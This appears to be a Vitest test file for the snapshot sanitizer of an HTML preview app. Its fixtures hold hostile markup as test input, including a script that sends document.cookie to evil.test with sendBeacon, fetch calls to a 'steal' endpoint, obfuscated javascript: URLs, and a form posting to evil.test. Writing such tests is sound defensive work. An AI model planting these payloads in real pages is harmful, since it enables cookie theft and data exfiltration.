// @vitest-environment jsdom
import { createElement, createRef } from 'react'
import { createRoot } from 'react-dom/client'
import { act } from 'react'
import { describe, expect, it, vi } from 'vitest'
import { captureDocumentSnapshot, sanitizeSnapshotHtml } from '../src/renderer/preview/snapshot'
import { stripUnsafeSnapshotMarkup } from '../src/shared/snapshot-sanitize'
import { PreviewFrame, type PreviewFrameHandle } from '../src/renderer/preview/PreviewFrame'
import { LocaleProvider } from '../src/renderer/i18n/locale'

describe('HTML preview DOM snapshot & sanitization', () => {
  it('converts JS-rendered <canvas> to <img src="data:image/png..."> and preserves inline <svg>', () => {
    const doc = document.implementation.createHTMLDocument('Chart Page')
    doc.body.innerHTML = `
      <div id="chart-wrap">
        <canvas id="bar" width="320" height="180" aria-label="Sales"></canvas>
        <svg viewBox="0 0 100 100" width="100" height="100"><circle cx="50" cy="50" r="40" /></svg>
      </div>
    `
    const canvas = doc.querySelector('canvas')!
    const fakeDataUrl = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII='
    vi.spyOn(canvas, 'toDataURL').mockReturnValue(fakeDataUrl)

    const snap = captureDocumentSnapshot(doc)
    expect(snap.taintedCanvasCount).toBe(0)
    expect(snap.html).toContain(`<img src="${fakeDataUrl}"`)
    expect(snap.html).not.toContain('<canvas')
    expect(snap.html).toContain('<svg')
    expect(snap.html).toContain('<circle')
  })

  it('strips inline <script> (e.g. network exfil attempts), on* handlers, and javascript: URLs', () => {
    const doc = document.implementation.createHTMLDocument('Hostile Page')
    doc.head.innerHTML = `<script>fetch("http://127.0.0.1:9999/steal")</script><meta http-equiv="refresh" content="0;url=https://evil.test">`
    doc.body.innerHTML = `
      <div data-gx-inspector="1">overlay</div>
      <p data-gx-sid="4" onclick="fetch('https://evil.test')" onmouseover="alert(1)">Hello</p>
      <a href="javascript:alert(1)">Click</a>
      <a href="  java\tscript:alert(2)">Obfuscated</a>
      <svg onload="alert(3)"><a xlink:href="javascript:alert(4)"><text>SVG</text></a></svg>
      <script>navigator.sendBeacon('https://evil.test', document.cookie)</script>
    `

    const snap = captureDocumentSnapshot(doc)
    expect(snap.html).not.toContain('<script')
    expect(snap.html).not.toContain('sendBeacon')
    expect(snap.html).not.toContain('onclick')
    expect(snap.html).not.toContain('onmouseover')
    expect(snap.html).not.toContain('onload')
    expect(snap.html.toLowerCase()).not.toContain('javascript:')
    expect(snap.html).not.toContain('data-gx-inspector')
    expect(snap.html).not.toContain('data-gx-sid')
    expect(snap.html).not.toContain('http-equiv="refresh"')
    expect(snap.html).toContain('Hello')
    expect(snap.html).toContain('<svg')

    // Host/main markup sanitizer defense in depth
    const rawHostile = `<div onclick="evil()"><a href="javascript:alert(1)">x</a><img src="data:image/png;base64,AAA"><script src="http://localhost:8080/x.js"></script></div>`
    const cleaned = sanitizeSnapshotHtml(rawHostile)
    expect(cleaned).not.toContain('<script')
    expect(cleaned).not.toContain('onclick')
    expect(cleaned.toLowerCase()).not.toContain('javascript:')
    expect(cleaned).toContain('data:image/png;base64,AAA')

    const mainStripped = stripUnsafeSnapshotMarkup(rawHostile)
    expect(mainStripped).not.toContain('<script')
    expect(mainStripped).not.toContain('onclick')
    expect(mainStripped.toLowerCase()).not.toContain('javascript:')
  })

  it('handles tainted <canvas> cleanly when toDataURL throws SecurityError', () => {
    const doc = document.implementation.createHTMLDocument('Tainted Canvas')
    doc.body.innerHTML = `
      <canvas id="tainted" width="200" height="100"></canvas>
      <canvas id="clean" width="50" height="50"></canvas>
      <p>Keep text</p>
    `
    const [tainted, clean] = [...doc.querySelectorAll('canvas')]
    vi.spyOn(tainted!, 'toDataURL').mockImplementation(() => {
      throw new DOMException('Tainted canvases may not be exported.', 'SecurityError')
    })
    vi.spyOn(clean!, 'toDataURL').mockReturnValue('data:image/png;base64,CLEAN')

    const snap = captureDocumentSnapshot(doc)
    expect(snap.taintedCanvasCount).toBe(1)
    expect(snap.html).toContain('data-gx-tainted-canvas="1"')
    expect(snap.html).toContain('src="data:image/png;base64,CLEAN"')
    expect(snap.html).toContain('Keep text')
  })

  it('captures snapshot over authenticated MessagePort and rejects when preview is not ready', async () => {
    ;(window as unknown as { htmlApi?: unknown }).htmlApi = {
      onLanguageChanged: () => () => {},
    }
    const host = document.createElement('div')
    document.body.appendChild(host)
    const ref = createRef<PreviewFrameHandle>()
    const root = createRoot(host)

    // 1. Not ready yet (url === null) -> returns null instead of printing blank page
    await act(async () => {
      root.render(
        createElement(
          LocaleProvider,
          { initial: 'en' },
          createElement(PreviewFrame, {
            ref,
            url: null,
            nonce: 1,
            token: 'tok-snap-123',
            version: 1,
            zoom: 100,
            onMessage: () => {},
          }),
        ),
      )
    })
    expect(ref.current!.isSnapshotReady()).toBe(false)
    expect(await ref.current!.captureSnapshot()).toBeNull()

    // 2. Preview mounted + authenticated MessageChannel established
    await act(async () => {
      root.render(
        createElement(
          LocaleProvider,
          { initial: 'en' },
          createElement(PreviewFrame, {
            ref,
            url: 'html-preview://view-2/',
            nonce: 2,
            token: 'tok-snap-123',
            version: 3,
            zoom: 100,
            onMessage: () => {},
          }),
        ),
      )
    })
    const iframe = host.querySelector('iframe')!
    const iframeWin = iframe.contentWindow as unknown as Window
    const ch = new MessageChannel()
    const receivedByInspector: unknown[] = []
    ch.port1.onmessage = (ev) => {
      receivedByInspector.push(ev.data)
      if (ev.data?.type === 'gx:captureSnapshot') {
        ch.port1.postMessage({
          type: 'gx:snapshot',
          version: 3,
          token: 'tok-snap-123',
          requestId: ev.data.requestId,
          html: '<!doctype html><html><body><img src="data:image/png;base64,OK"></body></html>',
          taintedCanvasCount: 0,
        })
      }
    }

    await act(async () => {
      window.dispatchEvent(
        new MessageEvent('message', {
          source: iframeWin,
          data: { type: 'gx:channel-init', token: 'tok-snap-123' },
          ports: [ch.port2],
        }),
      )
    })

    expect(ref.current!.isSnapshotReady()).toBe(true)
    const res = await ref.current!.captureSnapshot({ waitMs: 100, timeoutMs: 1500 })
    expect(res).toEqual({
      html: '<!doctype html><html><body><img src="data:image/png;base64,OK"></body></html>',
      taintedCanvasCount: 0,
    })
    expect(receivedByInspector.some((m) => (m as { type?: string })?.type === 'gx:captureSnapshot')).toBe(
      true,
    )

    ch.port1.close()
    await act(async () => {
      root.unmount()
    })
    host.remove()
  })

  it('strips iframe srcdoc, object, embed, untrusted base, form action, svg foreignObject/external use, and CSS @import', () => {
    const hostileMarkup = `
      <html>
        <head>
          <base href="https://evil.test/phish/">
          <style>
            @import url("https://evil.test/leak.css");
            @import 'http://127.0.0.1:8080/x.css';
            h1 { color: #222; }
          </style>
        </head>
        <body>
          <h1>Report Title</h1>
          <iframe srcdoc="<script>alert(1)</script><p>frame</p>"></iframe>
          <object data="https://evil.test/payload.swf"></object>
          <embed src="https://evil.test/plugin">
          <form action="https://evil.test/steal"><button formaction="javascript:alert(1)">Submit</button></form>
          <svg viewBox="0 0 100 100">
            <defs><circle id="local-dot" cx="10" cy="10" r="5" /></defs>
            <foreignObject width="50" height="50"><div><p>foreign</p></div></foreignObject>
            <use href="https://evil.test/sprite.svg#ext" />
            <use xlink:href="//evil.test/other.svg#ext2" />
            <use href="#local-dot" />
          </svg>
        </body>
      </html>
    `

    // 1. Live DOM captureDocumentSnapshot
    const doc = document.implementation.createHTMLDocument('Vector Test')
    doc.documentElement.innerHTML = hostileMarkup.replace(/<\/?html>/gi, '')
    for (const out of [
      captureDocumentSnapshot(doc).html,
      sanitizeSnapshotHtml(hostileMarkup),
      stripUnsafeSnapshotMarkup(hostileMarkup),
    ]) {
      expect(out).toContain('Report Title')
      expect(out).toContain('h1 { color: #222; }')
      expect(out).toContain('href="#local-dot"')
      expect(out).not.toMatch(/<iframe\b/i)
      expect(out).not.toContain('srcdoc')
      expect(out).not.toMatch(/<object\b/i)
      expect(out).not.toMatch(/<embed\b/i)
      expect(out).not.toMatch(/<base\b/i)
      expect(out).not.toContain('evil.test/phish')
      expect(out).not.toMatch(/\b(?:form)?action\s*=/i)
      expect(out).not.toMatch(/<foreignobject\b/i)
      expect(out).not.toContain('evil.test/sprite.svg')
      expect(out).not.toContain('evil.test/other.svg')
      expect(out).not.toMatch(/@import\b/i)
    }

    // Preserve trusted local asset <base href="html-asset://...">
    const localBaseDoc = `<html><head><base href="html-asset://local/dir/"></head><body><img src="chart.png"></body></html>`
    expect(sanitizeSnapshotHtml(localBaseDoc)).toContain('href="html-asset://local/dir/"')
    expect(stripUnsafeSnapshotMarkup(localBaseDoc)).toContain('href="html-asset://local/dir/"')
  })
})
